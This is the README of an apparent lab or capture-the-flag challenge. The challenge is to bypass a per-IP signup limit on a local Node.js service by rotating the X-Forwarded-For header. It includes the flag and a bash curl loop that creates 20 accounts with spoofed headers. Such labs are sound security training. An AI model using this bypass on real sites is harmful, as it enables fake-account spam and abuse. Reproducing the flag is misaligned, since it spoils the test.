# Registration Spam — Medium (X-Forwarded-For Bypass)
**Port:** 10302 | **Stack:** Node.js

## Objective
3 signups per IP. Bypass via rotating `X-Forwarded-For` on every request.
Flag: `FLAG{registration_spam_medium_ok}`

## Curl Hints
```bash
for i in $(seq 1 20); do
  curl -s -X POST http://localhost:10302/api/signup -H "Content-Type: application/json" \
    -H "X-Forwarded-For: 10.0.$i.1" \
    -d "{\"username\":\"m$i\",\"email\":\"m$i@test.com\",\"password\":\"x\"}" > /dev/null
done
curl http://localhost:10302/stats
```
